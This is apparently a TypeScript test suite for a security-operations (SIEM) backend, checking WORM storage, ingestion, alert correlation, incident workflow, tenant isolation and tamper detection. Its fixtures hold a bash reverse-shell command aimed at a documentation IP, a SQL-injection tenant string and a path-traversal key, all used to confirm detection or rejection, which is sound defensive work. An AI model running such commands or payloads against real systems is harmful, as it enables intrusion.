import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import test from 'node:test';
import express from 'express';
import http from 'node:http';

import { PostgresClientManager } from '../db/pgClient.ts';
import { WormObjectStoreService } from '../storage/wormObjectStore.ts';
import { processSiemIngestionBatch } from '../siemService.ts';
import { SocConsoleStoreService, SocDomainError } from '../socStoreService.ts';
import { v1Router } from '../v1Router.ts';

function makeTempDir(prefix: string): string {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

test('Step 1 DB & WORM Storage: enforces tenant safety, immutability, traversal protection, and tamper detection', async () => {
  const tmpDir = makeTempDir('gs-worm-db-');
  const prevDbUrl = process.env.DATABASE_URL;
  delete process.env.DATABASE_URL;

  try {
    const pgMgr = new PostgresClientManager();
    const health = await pgMgr.getHealthStatus();
    assert.equal(health.configured, false);
    assert.equal(health.mode, 'LOCAL_SANDBOX_FALLBACK');

    await assert.rejects(
      () => pgMgr.withTenantTransaction("tenant'; DROP TABLE tenants;--", async () => true),
      /Invalid tenant identifier/,
    );

    const worm = new WormObjectStoreService(tmpDir);
    const meta = worm.putWormObject({
      tenantId: 'tenant-bd-alpha',
      objectKey: 'forensics/case-1/capture.json',
      content: JSON.stringify({ evidence: 'pcap-digest', count: 42 }),
      actorUid: 'uid-analyst-1',
      retentionDays: 730,
      legalHold: true,
    });

    assert.equal(meta.lockMode, 'COMPLIANCE');
    assert.equal(meta.legalHold, true);
    assert.match(meta.sha256, /^[0-9a-f]{64}$/);

    const okVerify = worm.verifyWormObjectIntegrity({
      tenantId: 'tenant-bd-alpha',
      objectKey: 'forensics/case-1/capture.json',
    });
    assert.equal(okVerify.verified, true);

    // Block WORM overwrite
    assert.throws(
      () =>
        worm.putWormObject({
          tenantId: 'tenant-bd-alpha',
          objectKey: 'forensics/case-1/capture.json',
          content: '{"overwritten":true}',
          actorUid: 'uid-analyst-1',
        }),
      /WORM immutability violation/,
    );

    // Block path traversal
    assert.throws(
      () =>
        worm.putWormObject({
          tenantId: 'tenant-bd-alpha',
          objectKey: '../../etc/passwd',
          content: 'blocked',
          actorUid: 'uid-analyst-1',
        }),
      /Unsafe WORM object key|traversal/i,
    );

    // Detect physical tamper on disk
    const objDiskPath = path.join(tmpDir, 'worm-vault', 'tenant-bd-alpha', 'forensics', 'case-1', 'capture.json');
    fs.chmodSync(objDiskPath, 0o644);
    fs.writeFileSync(objDiskPath, '{"evidence":"tampered"}', 'utf8');

    const badVerify = worm.verifyWormObjectIntegrity({
      tenantId: 'tenant-bd-alpha',
      objectKey: 'forensics/case-1/capture.json',
    });
    assert.equal(badVerify.verified, false);
    assert.notEqual(badVerify.expectedSha256, badVerify.actualSha256);
  } finally {
    if (prevDbUrl !== undefined) process.env.DATABASE_URL = prevDbUrl;
    else delete process.env.DATABASE_URL;
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Step 2 SOC Backend: end-to-end ingestion, DLQ, dedup, cross-batch correlation, alert/incident workflows, MITRE coverage & tenant isolation', async () => {
  const tmpDir = makeTempDir('gs-soc-');
  try {
    const soc = new SocConsoleStoreService(tmpDir);
    const tenantA = 'tenant-bd-alpha';
    const tenantB = 'tenant-bd-beta';

    // 1. Connector registration & OT passive enforcement
    const otConn = await soc.registerConnector({
      tenantId: tenantA,
      name: 'PGCB Substation Passive Tap',
      connectorType: 'ot_passive_tap',
      authMode: 'MTLS_CERT',
      retryPolicy: 'EXPONENTIAL_BACKOFF',
      rateLimitPerMin: 500,
      otPassiveEnforced: false, // server must force true
      provenance: 'REAL',
      actorUid: 'uid-soc-lead',
      actorRole: 'SOC_MANAGER',
      correlationId: 'GS-test-conn-1',
    });
    assert.equal(otConn.otPassiveEnforced, true);
    assert.equal(otConn.authMode, 'PASSIVE_TAP');

    const blockedOtBatch = processSiemIngestionBatch(
      {
        tenantId: tenantA,
        connectorId: otConn.id,
        connectorType: 'ot_passive_tap',
        otPassiveEnforced: false,
        rateLimitPerMin: 500,
        provenance: 'REAL',
        events: [{ action: 'modbus.read', summary: 'Normal sensor read' }],
      },
      'uid-soc-lead',
      'GS-test-ot-deny',
    );
    assert.equal(blockedOtBatch.ok, false);
    if (!blockedOtBatch.ok) {
      assert.equal(blockedOtBatch.statusCode, 403);
    }

    // 2. Ingestion batch: 1 reverse shell + 1 malformed (quarantined) + 2 auth failures
    const linuxConn = await soc.registerConnector({
      tenantId: tenantA,
      name: 'Gov Portal Linux Audit',
      connectorType: 'linux_audit',
      authMode: 'MTLS_CERT',
      retryPolicy: 'EXPONENTIAL_BACKOFF',
      rateLimitPerMin: 1000,
      otPassiveEnforced: false,
      provenance: 'REAL',
      actorUid: 'uid-soc-lead',
      actorRole: 'SOC_MANAGER',
      correlationId: 'GS-test-conn-2',
    });

    const batch1Input = {
      tenantId: tenantA,
      connectorId: linuxConn.id,
      connectorType: 'linux_audit' as const,
      otPassiveEnforced: false,
      rateLimitPerMin: 1000,
      provenance: 'REAL' as const,
      events: [
        {
          sourceEventId: 'evt-shell-1',
          category: 'PROCESS_ACTIVITY',
          severity: 'CRITICAL',
          sourceHost: 'web-gov-01',
          targetAsset: 'bangladesh.gov.bd',
          actorLabel: 'www-data',
          action: 'process.exec',
          outcome: 'SUCCESS',
          summary: 'bash -i >& /dev/tcp/198.51.100.77/4444 0>&1 reverse shell',
        },
        { badPayload: true },
        {
          sourceEventId: 'evt-auth-1',
          category: 'AUTHENTICATION',
          severity: 'MEDIUM',
          sourceHost: 'idp-01',
          targetAsset: 'sso.gov.bd',
          actorLabel: 'root',
          action: 'ssh.login.failed',
          outcome: 'FAILURE',
          summary: 'Failed SSH login #1',
        },
        {
          sourceEventId: 'evt-auth-2',
          category: 'AUTHENTICATION',
          severity: 'MEDIUM',
          sourceHost: 'idp-01',
          targetAsset: 'sso.gov.bd',
          actorLabel: 'root',
          action: 'ssh.login.failed',
          outcome: 'FAILURE',
          summary: 'Failed SSH login #2',
        },
      ],
    };

    const proc1 = processSiemIngestionBatch(batch1Input, 'uid-analyst-1', 'GS-test-ing-1');
    assert.equal(proc1.ok, true);
    if (!proc1.ok) throw new Error('Expected proc1 ok');

    const commit1 = await soc.commitIngestedBatch({
      batch: proc1.result,
      actorUid: 'uid-analyst-1',
      actorRole: 'SOC_ANALYST',
    });
    assert.equal(commit1.persistedAccepted, 3);
    assert.equal(commit1.persistedQuarantined, 1);
    assert.equal(commit1.persistedAlerts, 1); // GS-SIEM-001 reverse shell only (only 2 auth failures so far)

    // Replay same batch -> must deduplicate 100%
    const replayCommit = await soc.commitIngestedBatch({
      batch: proc1.result,
      actorUid: 'uid-analyst-1',
      actorRole: 'SOC_ANALYST',
    });
    assert.equal(replayCommit.persistedAccepted, 0);
    assert.equal(replayCommit.skippedExistingDuplicates, 4);

    // 3. Second batch brings 3rd auth failure -> cross-batch correlation creates GS-SIEM-003!
    const proc2 = processSiemIngestionBatch(
      {
        tenantId: tenantA,
        connectorId: linuxConn.id,
        connectorType: 'linux_audit',
        otPassiveEnforced: false,
        rateLimitPerMin: 1000,
        provenance: 'REAL',
        events: [
          {
            sourceEventId: 'evt-auth-3',
            category: 'AUTHENTICATION',
            severity: 'HIGH',
            sourceHost: 'idp-01',
            targetAsset: 'sso.gov.bd',
            actorLabel: 'root',
            action: 'ssh.login.failed',
            outcome: 'FAILURE',
            summary: 'Failed SSH login #3 from external ASN',
          },
        ],
      },
      'uid-analyst-1',
      'GS-test-ing-2',
    );
    assert.equal(proc2.ok, true);
    if (!proc2.ok) throw new Error('Expected proc2 ok');
    await soc.commitIngestedBatch({
      batch: proc2.result,
      actorUid: 'uid-analyst-1',
      actorRole: 'SOC_ANALYST',
    });

    const corrRes = soc.runCrossBatchCorrelation({
      tenantId: tenantA,
      windowHours: 24,
      actorUid: 'uid-analyst-1',
      actorRole: 'SOC_ANALYST',
      correlationId: 'GS-test-corr-1',
    });
    assert.equal(corrRes.newAlertsCreated.length, 1);
    assert.equal(corrRes.newAlertsCreated[0].ruleId, 'GS-SIEM-003');

    // 4. Alert triage state machine & promotion to incident
    const alerts = soc.listAlerts({ tenantId: tenantA });
    assert.equal(alerts.length, 2);
    const revShellAlert = alerts.find((a) => a.ruleId === 'GS-SIEM-001')!;

    await assert.rejects(
      () =>
        soc.triageAlert({
          tenantId: tenantA,
          alertId: revShellAlert.id,
          nextStatus: 'RESOLVED', // invalid directly from OPEN
          triageNotes: 'Attempt invalid transition',
          actorUid: 'uid-analyst-1',
          actorRole: 'SOC_ANALYST',
          correlationId: 'GS-test-triage-bad',
        }),
      (err) => err instanceof SocDomainError && err.statusCode === 409,
    );

    const triaged = await soc.triageAlert({
      tenantId: tenantA,
      alertId: revShellAlert.id,
      nextStatus: 'TRIAGED',
      triageNotes: 'Confirmed bash reverse shell spawned by compromised PHP worker',
      assignToSelf: true,
      actorUid: 'uid-analyst-1',
      actorRole: 'SOC_ANALYST',
      correlationId: 'GS-test-triage-ok',
    });
    assert.equal(triaged.status, 'TRIAGED');

    const promoted = await soc.promoteAlertToIncident({
      tenantId: tenantA,
      alertId: revShellAlert.id,
      priority: 'P1',
      analystNotes: 'Escalating critical reverse shell on bangladesh.gov.bd',
      actorUid: 'uid-analyst-1',
      actorRole: 'SOC_ANALYST',
      correlationId: 'GS-test-promote-1',
    });
    assert.equal(promoted.alert.status, 'ESCALATED');
    assert.equal(promoted.incident.priority, 'P1');
    assert.equal(promoted.incident.status, 'NEW');

    // 5. Incident lifecycle & mandatory closure summary gate
    await soc.transitionIncident({
      tenantId: tenantA,
      incidentId: promoted.incident.id,
      nextStatus: 'CONTAINMENT',
      priority: 'P1',
      analystNotes: 'Isolated web worker host',
      postIncidentSummary: '',
      newEvidenceRef: 'sha256:capture-001',
      actorUid: 'uid-soc-lead',
      actorRole: 'SOC_MANAGER',
      correlationId: 'GS-test-inc-1',
    });
    await soc.transitionIncident({
      tenantId: tenantA,
      incidentId: promoted.incident.id,
      nextStatus: 'RECOVERY',
      priority: 'P1',
      analystNotes: 'Rebuilt container from signed image',
      postIncidentSummary: '',
      actorUid: 'uid-soc-lead',
      actorRole: 'SOC_MANAGER',
      correlationId: 'GS-test-inc-2',
    });

    await assert.rejects(
      () =>
        soc.transitionIncident({
          tenantId: tenantA,
          incidentId: promoted.incident.id,
          nextStatus: 'CLOSED',
          priority: 'P1',
          analystNotes: 'Done',
          postIncidentSummary: 'short', // < 8 chars
          actorUid: 'uid-soc-lead',
          actorRole: 'SOC_MANAGER',
          correlationId: 'GS-test-inc-bad-close',
        }),
      (err) => err instanceof SocDomainError && err.statusCode === 422,
    );

    const closedInc = await soc.transitionIncident({
      tenantId: tenantA,
      incidentId: promoted.incident.id,
      nextStatus: 'CLOSED',
      priority: 'P1',
      analystNotes: 'Verified clean',
      postIncidentSummary: 'Root cause patched, compromised worker terminated, integrity restored.',
      actorUid: 'uid-soc-lead',
      actorRole: 'SOC_MANAGER',
      correlationId: 'GS-test-inc-close',
    });
    assert.equal(closedInc.status, 'CLOSED');
    assert.equal(closedInc.closedByUid, 'uid-soc-lead');

    // 6. MITRE ATT&CK Coverage & Tenant Isolation
    const mitreA = soc.getMitreCoverage(tenantA);
    assert.ok(mitreA.summary.detectedTechniquesCount >= 2);
    const t1059 = mitreA.techniques.find((t) => t.techniqueId === 'T1059.004');
    assert.ok(t1059);
    assert.equal(t1059.activeAlertCount, 1); // ESCALATED is active

    // Cross-tenant isolation: Tenant B sees zero records & cannot touch Tenant A alerts
    assert.equal(soc.listEvents({ tenantId: tenantB }).length, 0);
    assert.equal(soc.listAlerts({ tenantId: tenantB }).length, 0);
    assert.equal(soc.listIncidents(tenantB).length, 0);
    await assert.rejects(
      () =>
        soc.triageAlert({
          tenantId: tenantB,
          alertId: revShellAlert.id,
          nextStatus: 'FALSE_POSITIVE',
          triageNotes: 'Cross-tenant attempt',
          actorUid: 'uid-attacker-b',
          actorRole: 'SOC_ANALYST',
          correlationId: 'GS-test-cross-tenant',
        }),
      (err) => err instanceof SocDomainError && err.statusCode === 404,
    );

    // 7. Connector revocation is terminal
    const revoked = await soc.updateConnectorStatus({
      tenantId: tenantA,
      connectorId: linuxConn.id,
      nextStatus: 'REVOKED',
      actorUid: 'uid-soc-lead',
      actorRole: 'SOC_MANAGER',
      correlationId: 'GS-test-revoke',
    });
    assert.equal(revoked.status, 'REVOKED');
    await assert.rejects(
      () =>
        soc.updateConnectorStatus({
          tenantId: tenantA,
          connectorId: linuxConn.id,
          nextStatus: 'ACTIVE',
          actorUid: 'uid-soc-lead',
          actorRole: 'SOC_MANAGER',
          correlationId: 'GS-test-unrevoke',
        }),
      (err) => err instanceof SocDomainError && err.statusCode === 409,
    );

    // 8. Cryptographic WORM Audit Chain Verification
    const auditBeforeTamper = soc.getAuditTrailAndVerify(tenantA);
    assert.equal(auditBeforeTamper.chainVerification.status, 'VERIFIED');
    assert.ok(auditBeforeTamper.chainVerification.checkedCount >= 8);

    // Tamper stored JSON file directly and verify detection
    const storeFile = path.join(tmpDir, 'soc-console-store.json');
    const rawJson = JSON.parse(fs.readFileSync(storeFile, 'utf8')) as {
      auditLogs: { tenantId: string; summary: string }[];
    };
    const targetAudit = rawJson.auditLogs.find((l) => l.tenantId === tenantA);
    assert.ok(targetAudit);
    targetAudit.summary = 'TAMPERED_SUMMARY';
    fs.writeFileSync(storeFile, JSON.stringify(rawJson), 'utf8');

    const reloadedSoc = new SocConsoleStoreService(tmpDir);
    const auditAfterTamper = reloadedSoc.getAuditTrailAndVerify(tenantA);
    assert.equal(auditAfterTamper.chainVerification.status, 'TAMPER_DETECTED');
    assert.ok(auditAfterTamper.chainVerification.brokenSequences.length >= 1);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Step 2 API Security Gate: /api/v1/siem/* endpoints fail closed with 401 RFC9457 when unauthenticated', async () => {
  const app = express();
  app.use(express.json());
  app.use('/api/v1', v1Router);

  const server = http.createServer(app);
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', () => resolve()));

  try {
    const addr = server.address();
    assert.ok(addr && typeof addr === 'object');
    const base = `http://127.0.0.1:${addr.port}/api/v1`;

    for (const [method, endpoint] of [
      ['GET', '/siem/connectors?tenantId=tenant-bd-sovereign-pilot'],
      ['GET', '/siem/events?tenantId=tenant-bd-sovereign-pilot'],
      ['GET', '/siem/alerts?tenantId=tenant-bd-sovereign-pilot'],
      ['GET', '/siem/incidents?tenantId=tenant-bd-sovereign-pilot'],
      ['GET', '/siem/mitre-coverage?tenantId=tenant-bd-sovereign-pilot'],
      ['GET', '/siem/audit-logs?tenantId=tenant-bd-sovereign-pilot'],
      ['POST', '/siem/correlate'],
    ] as const) {
      const res = await fetch(`${base}${endpoint}`, {
        method,
        headers: { 'Content-Type': 'application/json' },
        body: method === 'POST' ? JSON.stringify({ tenantId: 'tenant-bd-sovereign-pilot' }) : undefined,
      });
      assert.equal(res.status, 401, `Expected 401 for ${method} ${endpoint}, got ${res.status}`);
      const problem = (await res.json()) as { type: string; status: number; correlation_id: string };
      assert.equal(problem.status, 401);
      assert.ok(problem.correlation_id.startsWith('GS-'));
    }
  } finally {
    await new Promise<void>((resolve) => server.close(() => resolve()));
  }
});
